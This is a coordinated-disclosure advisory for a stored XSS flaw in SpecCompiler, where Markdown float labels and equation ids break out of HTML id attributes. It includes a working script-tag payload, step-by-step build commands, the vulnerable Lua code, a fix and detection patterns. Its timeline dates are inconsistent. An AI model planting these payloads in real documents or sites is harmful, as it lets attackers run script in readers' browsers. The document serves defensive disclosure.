# Security Advisory — Stored Cross-Site Scripting (XSS) via float label/anchor and equation id (HTML attribute breakout) in SpecCompiler

![CWE-79](https://img.shields.io/badge/CWE--79-555555?style=flat-square) ![STORED_XSS](https://img.shields.io/badge/STORED_XSS-orange?style=flat-square) ![Severity Medium](https://img.shields.io/badge/SEVERITY-Medium-orange?style=flat-square&labelColor=555555) ![Status Reported](https://img.shields.io/badge/STATUS-Reported%2012--19--2026-blue?style=flat-square)

> **Publication date:** 12/19/2026
> **Last updated:** 12/19/2026
> **Severity:** Medium
> **CVSS:** 6.1 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`
> **CWE:** CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')
> **Status:** Draft — reported to the maintainer on 12/19/2026 (awaiting response); CVE request in progress at VulDB
> **Affected versions:** v0.7 and earlier
> **Vendor Resolved new version:** [to be confirmed]

---

## 1. Executive summary

SpecCompiler builds HTML anchors and equation containers from float labels and equation identifiers using raw string formatting, without slugification or escaping. Float labels are not normalized, so a label containing `"` closes the attribute value and injects arbitrary markup, including a `<script>` element. The label comes from the untrusted Markdown (the float's fence info string and the equation id), is stored in the build database, and is emitted unescaped into the generated HTML. Because the generated pages are bundled into the HTML web app, the payload is stored and executes when any reader opens the generated site.

Notably, the project **already has** a `slugify` helper (`label_utils.slugify`) and applies it to labels derived from a title (`compute_label_from_title`), but **not** to an explicit user-supplied label (`compute_float_label`) nor to the anchor computed in `get_float_anchor`. The fix is largely to apply the existing helper on those two paths and to escape the attribute sinks.

## 2. Affected products

- **Product:** SpecCompiler (SpecIR)
- **Analyzed version:** commit `5a3129f04436922bed55624963f3fdf6e1f86afa` (main, 2026-10-21)
- **Affected versions:** **v0.7 and earlier.** The same `filters/html.lua` / `label_utils.lua` code is present in v0.7.
- **Vendor repository:** https://github.com/SpecIR/SpecCompiler
- **Component:** `models/default/filters/html.lua` (`html_bookmark`, `html_numbered_equation`), `src/pipeline/shared/label_utils.lua` (`compute_float_label`), `src/pipeline/initialize/spec_floats.lua` (anchor computation)
- **Related advisories:** `06-stored-xss-float-caption`, `11-stored-xss-section-id` (same class — unescaped user text in `html.lua`); may be consolidated into one "stored XSS via unescaped fields in the HTML filter" report
- **Access vector:** network — the generated HTML/web app is served to and opened by a victim; the payload is embedded at build time from an untrusted document
- **Unaffected:** not assessed

## 3. Vulnerability description

Float labels and equation identifiers are user-controlled through the Markdown fence info string (for example ```` ```src.bash:evil"><script>...````). During initialization, `label_utils.compute_float_label` builds the label as `prefix .. ":" .. user_label` **without slugifying the user part**, and `spec_floats.get_float_anchor` derives the HTML anchor from that user label directly (`float.label:match(":(.+)$")`). The HTML filter then formats the anchor with `string.format('<a id="%s" class="bookmark"></a>', bm_name)` and the equation id with `string.format(' id="%s"', identifier)`. Neither value is escaped, so a `"` in the label closes the attribute and injects markup; a `<script>` element can be inserted and will execute when the page is viewed.

The anchor flows from `get_float_anchor` (INITIALIZE) through `float_anchor.ref_anchor` and the `bookmark-start:ID:NAME` marker emitted in `emit_float.lua`, which the HTML filter converts via `html_bookmark` — carrying the raw user label all the way into the `id` attribute.

This is the same class of defect as advisories `06` (float caption) and `11` (section id): user-controlled text reaches raw markup without escaping. They should be addressed together with a shared escaping/slugification helper. (It is distinct from `08`, raw HTML passthrough.)

### Required conditions

- **Authentication:** none for the victim viewing the generated site.
- **Privilege:** none.
- **Access vector:** network — the generated web app/page is opened by the victim.
- **User interaction:** required — the victim opens the generated HTML page or web app.
- **Configuration:** an HTML output (default) generated from an untrusted document containing a float label or equation id with special characters.

## 4. Impact

### Impact on confidentiality

Low. Script can read data accessible to the generated page's origin.

### Impact on integrity

Low. Script can modify the page presented to the victim.

### Impact on availability

None directly.

The scope is changed (`S:C`) because script executes in the victim's browser context.

## 5. Classification

### CVSS

- **CVSS 3.1:** 6.1 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`
  - `AV:N` — the generated page is viewed in a browser over the network.
  - `AC:L` — a crafted label is sufficient.
  - `PR:N` — no privileges.
  - `UI:R` — the victim must open the generated page.
  - `S:C` — script executes in the victim's browser context.
  - `C:L/I:L/A:N` — limited confidentiality and integrity impact.
- **CVSS 4.0:** to be confirmed.

### CWE

- CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')

### CAPEC

- CAPEC-592 — Stored XSS

## 6. Exploitation scenario

1. The attacker prepares a Markdown document containing a float whose label includes a quote and a script element, for example ```` ```src.bash:evil"><script>alert('poc-san')</script> ````.
2. The document is included in a project that generates an HTML output.
3. The victim builds the project; the label is stored (not slugified) and emitted into the anchor/container markup unescaped.
4. The victim (or any reader) opens the generated page.
5. The injected `<script>` executes in the reader's browser.

## 7. Technical evidence

### Affected component (file:line)

- `models/default/filters/html.lua:47-49` (`html_bookmark`) — float label inserted into `id="%s"` without escaping.
- `models/default/filters/html.lua:74-83` (`html_numbered_equation`) — equation identifier inserted into `id="%s"` without escaping.
- `src/pipeline/shared/label_utils.lua:81-85` (`compute_float_label`) — user label not slugified (while `compute_label_from_title` at line 66 does slugify, and `slugify` exists at lines 35-49).
- `src/pipeline/initialize/spec_floats.lua:78-96` (`get_float_anchor`) — anchor built from the raw user label.

### Vulnerable code

`models/default/filters/html.lua:47-49` at commit `5a3129f0`:

```lua
local function html_bookmark(bm_id, bm_name)
    return string.format('<a id="%s" class="bookmark"></a>', bm_name)
end
```

`models/default/filters/html.lua:74-83`:

```lua
local function html_numbered_equation(mathml, seq_name, number, identifier)
    local id_attr = identifier and identifier ~= "" and string.format(' id="%s"', identifier) or ""
    -- MathML is natively supported by modern browsers
    local math_html = mathml and mathml ~= "" and mathml or '<span class="math-placeholder">[Equation]</span>'
    return string.format([[
<div class="equation-container"%s>
  <div class="equation-content">%s</div>
  <div class="equation-number">(%s)</div>
</div>]], id_attr, math_html, tostring(number or "1"))
end
```

`src/pipeline/shared/label_utils.lua:81-85`:

```lua
function M.compute_float_label(type_prefix, user_label)
    local prefix = type_prefix and type_prefix:lower() or "unk"
    local label = user_label or ""
    return prefix .. ":" .. label
end
```

`src/pipeline/initialize/spec_floats.lua:78-96` (excerpt):

```lua
local function get_float_anchor(float, data)
    local type_ref = float.type_ref or ""
    local type_prefix = get_type_prefix(data, type_ref)
    local user_label = float.label and float.label:match(":(.+)$") or float.label or ""

    if float.parent_object_id then
        local parent = data:query_one(Queries.content.select_object_pid_by_id, { id = float.parent_object_id })
        if parent and parent.pid then
            return parent.pid .. "-" .. type_prefix .. "-" .. user_label
        end
    end
    return type_prefix .. "-" .. user_label
end
```

Attacker-controlled Markdown:

```markdown
```src.bash:evil"><script>alert('poc-san')</script>{caption="label payload"}
echo "label payload"
```
```

### Observed result

The real HTML filter produced a broken anchor and injected a `<script>` element, also present in the bundled web app:

```text
243:<a id="listing-evil"><script>alert('poc-san')</script>" class="bookmark"></a>
index.html (app bundlado) contém o payload: 1
```

For an equation label, the id attribute is similarly broken (`id="x"><img src=y onerror=...>">`). A packaged runner (`poc.sh`) reproduces the flow (the script uses the marker `Poc-San-Script`).

### Screenshots

The screenshots below are produced by the manual walkthrough in section 8 (see the step mapping there).

<table>
  <tr>
    <td><img src="images/poc-07-label-payload.png" alt="attribute breakout via float label in generated HTML" width="320"></td>
    <td><img src="images/poc-07-label-script.png" alt="injected script executing in the browser (manual open)" width="320"></td>
    <td><img src="images/poc-07-label-script-poc.png" alt="injected script executing when opened by the packaged poc.sh runner" width="320"></td>
  </tr>
  <tr>
    <td align="center">Label breaks out of the <code>id</code> attribute (steps 1–3)</td>
    <td align="center">Injected script executes in the browser (step 4, manual)</td>
    <td align="center">Same execution via the packaged <code>poc.sh</code> run (step 4, script)</td>
  </tr>
</table>

## 8. Proof of concept — manual walkthrough

This section is written to be executed **by hand**, one step at a time, so each step can be captured in a screenshot. Run everything in an isolated test machine or container.

> Before you start: this is a Linux/macOS `bash` walkthrough. Copy the commands exactly. After each step there is an **Expected result** block — that is the moment to take the corresponding screenshot.

**Screenshot map**

| Screenshot file | Produced by |
|---|---|
| `images/poc-07-label-payload.png` | Steps 1–3 (the malicious label in the source and the broken `id` in the generated HTML) |
| `images/poc-07-label-script.png` | Step 4 (the browser executing the injected `<script>`, opened manually) |
| `images/poc-07-label-script-poc.png` | Step 4 via the packaged `poc.sh` (the runner opens the page and the script executes) |

A packaged runner (`poc.sh`) performs all of the steps below (use `NO_OPEN=1` to skip opening the browser).

### Step 0 — Tools and environment

```bash
pandoc --version | head -1

export SPECCOMPILER_HOME="$HOME/SpecCompiler"
export VENDOR="$HOME/specc-vendor"
export SPECCOMPILER_DIST="$VENDOR"
export LUA_PATH="$SPECCOMPILER_HOME/src/?.lua;$SPECCOMPILER_HOME/src/?/init.lua;$SPECCOMPILER_HOME/?.lua;$SPECCOMPILER_HOME/?/init.lua;$VENDOR/?.lua;$VENDOR/?/init.lua;$VENDOR/slaxml/?.lua;;"
export LUA_CPATH="$VENDOR/?.so;$VENDOR/?/?.so;;"
git -C "$SPECCOMPILER_HOME" rev-parse HEAD
```

**Expected result:** the Pandoc version and the commit:
```text
5a3129f04436922bed55624963f3fdf6e1f86afa
```

### Step 1 — Project with the payload in the float label

````bash
W="$HOME/xss-label-poc"; rm -rf "$W"; mkdir -p "$W/proj"; cd "$W/proj"

cat > project.yaml <<'YAML'
project:
  code: XSS
  name: stored XSS PoC (float label)
template: default
output_dir: build/
doc_files: [doc.md]
outputs:
  - format: html5
    path: www/{spec_id}.html
html5:
  standalone: true
YAML

cat > doc.md <<'MD'
# Stored XSS via float label

```src.bash:evil"><script>alert('poc-san')</script>{caption="label payload"}
echo "label payload"
```
MD

cat doc.md
````

**Expected result:** `doc.md` showing the float whose **label** (after `src.bash:`) is `evil"><script>alert('poc-san')</script>`.

### Step 2 — Run the build

```bash
cd "$W/proj"
pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null
```

**Expected result (excerpt):**
```text
INFO  Generated html5: build/www/doc.html
INFO  [HTML-POST] Generated web app: build/www/index.html
```

### Step 3 — Evidence: the label broke the `id` attribute

```bash
grep -n "alert('poc-san')" build/www/doc.html
echo "index.html contém: $(grep -c "alert('poc-san')" build/www/index.html)"
```

**Expected result:**
```text
243:<a id="listing-evil"><script>alert('poc-san')</script>" class="bookmark"></a>
index.html contém: 1
```

> **Screenshot 1 (`images/poc-07-label-payload.png`):** the `doc.md` with the malicious label and the broken `<a id=...><script>` line in the generated HTML.

### Step 4 — Execute in the browser

```bash
firefox "$W/proj/build/www/index.html" &
# or: chromium "$W/proj/build/www/index.html" &
# or serve it: cd "$W/proj/build/www" && python3 -m http.server 8000  (then http://localhost:8000/index.html)
```

**Expected result:** opening the page executes `<script>alert('poc-san')</script>`.

> **Screenshot 2 (`images/poc-07-label-script.png`):** the browser executing the `alert('poc-san')` (opened manually).
>
> **Screenshot 3 (`images/poc-07-label-script-poc.png`):** the same execution when the page is opened by the packaged `poc.sh` runner (the script uses the marker `Poc-San-Script`, so the dialog shows `Poc-San-Script`).

### Step 5 — Verify the fix (optional)

The fix in section 11 escapes the id value and/or slugifies the label:

```bash
lua5.4 - <<'LUA'
local function esc(s)
  return (tostring(s or ""):gsub("[&<>\"]", { ["&"]="&amp;", ["<"]="&lt;", [">"]="&gt;", ['"']="&quot;" }))
end
local function slug(s) return (tostring(s or ""):lower():gsub("[^%w%-%._]", "-")) end
local bm = [[listing-evil"><script>alert(1)</script>]]
local e  = esc(bm)
print("bookmark : "..bm)
print("escaped  : "..e)
print("slugified: "..slug(bm))
print((e:find("[<>\"]") == nil) and "[PASS] ancora neutralizada" or "[FAIL] ainda injetavel")
LUA
```

**Expected result:**
```text
escaped  : listing-evil&quot;&gt;&lt;script&gt;alert(1)&lt;/script&gt;
slugified: listing-evil---script-alert-1---script-
[PASS] ancora neutralizada
```

### Step 6 — Cleanup

```bash
rm -rf "$HOME/xss-label-poc"
```

**Expected result:** no output.

### Notes and limitations

- Execution is observed in a browser; the terminal only shows the broken `id` in the HTML.
- The label also feeds the client-side search index (`search.js`), linking this advisory to the DOM-XSS one (`10`).
- Do not run this against systems you do not own or are not authorized to test.

## 9. Reproduction steps (summary)

1. Create a project with a document containing a float whose label includes a `"` and a `<script>` element.
2. Run the build (or `poc.sh`).
3. Inspect the generated HTML for the broken `id` attribute and injected script.
4. Open the generated page and observe execution.

## 10. Mitigation

- Slugify float labels and equation identifiers (restrict to a safe character set) before they are used as HTML ids or anchors — the existing `label_utils.slugify` can be reused on the `compute_float_label` and `get_float_anchor` paths.
- HTML-escape every value inserted into a quoted attribute, at minimum `"` and `&`.
- Prefer building anchors and containers through the Pandoc AST so the writer handles escaping.
- Add regression tests with labels containing `"`, `<`, `>`, and spaces.

## 11. Fix

Recommended change: slugify labels and escape attribute values at every raw-markup sink.

```lua
local function esc(s)
    return (tostring(s or ""):gsub("[&<>\"]", {
        ["&"] = "&amp;", ["<"] = "&lt;", [">"] = "&gt;", ['"'] = "&quot;",
    }))
end

local function html_bookmark(bm_id, bm_name)
    return string.format('<a id="%s" class="bookmark"></a>', esc(bm_name))
end

-- html_numbered_equation:
local id_attr = identifier and identifier ~= ""
    and string.format(' id="%s"', esc(identifier)) or ""

-- label_utils.compute_float_label: reuse the existing slugify on the user label
local label = M.slugify(user_label or "")
return prefix .. ":" .. label
```

### Implemented change

[to be completed]

## 12. Detection and indicators

- Float labels or equation ids containing `"`, `<`, `>`, or spaces.
- Generated HTML with a broken `id` attribute or an unexpected `<script>`/`<img>` inside an anchor or equation container.
- `id="..."` values followed by markup that is not part of the expected template.

### Example log search

```bash
# Flag suspicious float labels in sources
grep -rnE '```[a-z]+:[^`{]*[<>"]' --include=*.md . 2>/dev/null
# Flag injected markup near bookmarks/equations in generated output
grep -rnE 'class="bookmark"|equation-container' build/www/*.html 2>/dev/null | grep -E '<script|onerror=|<img'
```

## 13. Disclosure timeline

> Fill each row as the coordinated-disclosure process advances. Do not leave this table empty
> when submitting to a CNA — at minimum the first-notification row must be dated.

| Date | Event |
|------|-------|
| 12/19/2026 | Vulnerability identified and reproduced in an isolated lab |
| 12/18/2026 | First notification sent to the maintainer |
| [DD/MM/YYYY] | Acknowledgement received |
| [DD/MM/YYYY] | Vulnerability validated |
| [DD/MM/YYYY] | CVE requested |
| [DD/MM/YYYY] | Fix available |
| [DD/MM/YYYY] | Advisory published |
| 12/19/2026 | Last update |

## 14. Vendor communication

- **Vendor:** SpecCompiler (SpecIR)
- **Private channel attempted:** [GitHub "Report a vulnerability" (Security tab) / maintainer email] — [to be completed]
- **Date of first notification:** 12/19/2026
- **Proposed disclosure deadline:** [DD/MM/YYYY] (e.g. 90 days from first contact)
- **Response status:** [to be completed]
- **Vendor position:** [to be completed]

## 15. Credits

The vulnerability was identified and reported by:

| Role | Name |
|------|------|
| Researcher (discovery and report) | Marcus Santos (M4r7vini) |

## 16. References

- CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting'): https://cwe.mitre.org/data/definitions/79.html
- CAPEC-592 — Stored XSS: https://capec.mitre.org/data/definitions/592.html
- OWASP — Cross Site Scripting (XSS): https://owasp.org/www-community/attacks/xss/
- Vendor repository: https://github.com/SpecIR/SpecCompiler

## 17. Revision history

| Version | Date | Description |
|---------|------|-------------|
| 1.0 | 12/19/2026 | Initial publication |

## 18. Legal notice

This advisory is published for educational, defensive, and security-improvement purposes.

The information presented was obtained in an authorized environment and disclosed responsibly or in a coordinated manner. The author does not encourage the use of this information for unauthorized access, service disruption, privacy violations, or any illegal activity.

Use of the information in this document is the sole responsibility of the reader.

## 19. Contact

- Email: marcus.vini.gyn@gmail.com

